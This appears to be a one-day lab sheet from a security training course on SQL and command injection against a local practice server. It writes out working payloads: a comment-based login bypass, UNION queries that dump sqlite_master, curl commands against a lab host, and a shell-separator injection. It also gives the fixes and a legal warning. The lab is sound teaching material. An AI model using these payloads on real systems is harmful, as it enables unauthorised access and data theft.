# Day 19 — Injection: when data becomes code (≈90 min)

## Setup
`./labctl day 19`, browser at http://127.0.0.1:8080/

## Learn — SQL injection
The server builds: `select … where username='INPUT' and password='INPUT'`.
- Type `'` as username → an **SQL error** shows the input reaches SQL unescaped.
- `admin' --` → `where username='admin' -- ' and password='…'` — the rest is a comment.
- Numeric parameter `?id=1`: try `?id=2-1`, `?id=1 and 1=2`, then `?id=0 union select …` with the same number of columns.
  SQLite table list: `select name, sql from sqlite_master`.
```bash
curl -s --data-urlencode "u=admin' --" -d p=x http://target.test:8080/l7/
curl -s --get --data-urlencode "id=0 union select name, sql from sqlite_master" http://target.test:8080/l7/products
```
## Learn — command injection
The server runs a shell command with your input. Separators: `;` `&&` `|` `$(…)`. Start harmless: `localhost; id`.

## Do
- **L7** two flags: login bypass, and the `secrets` table via UNION.
- **L8** read `l8_flag.txt`.
- Fix: parameterised queries (`?` placeholders) / never pass input to a shell, use an allow-list.

## Rules
Only the target you are given. These techniques against systems you have no permission for are a crime in Latvia (Krimināllikums 241.–243. pants).
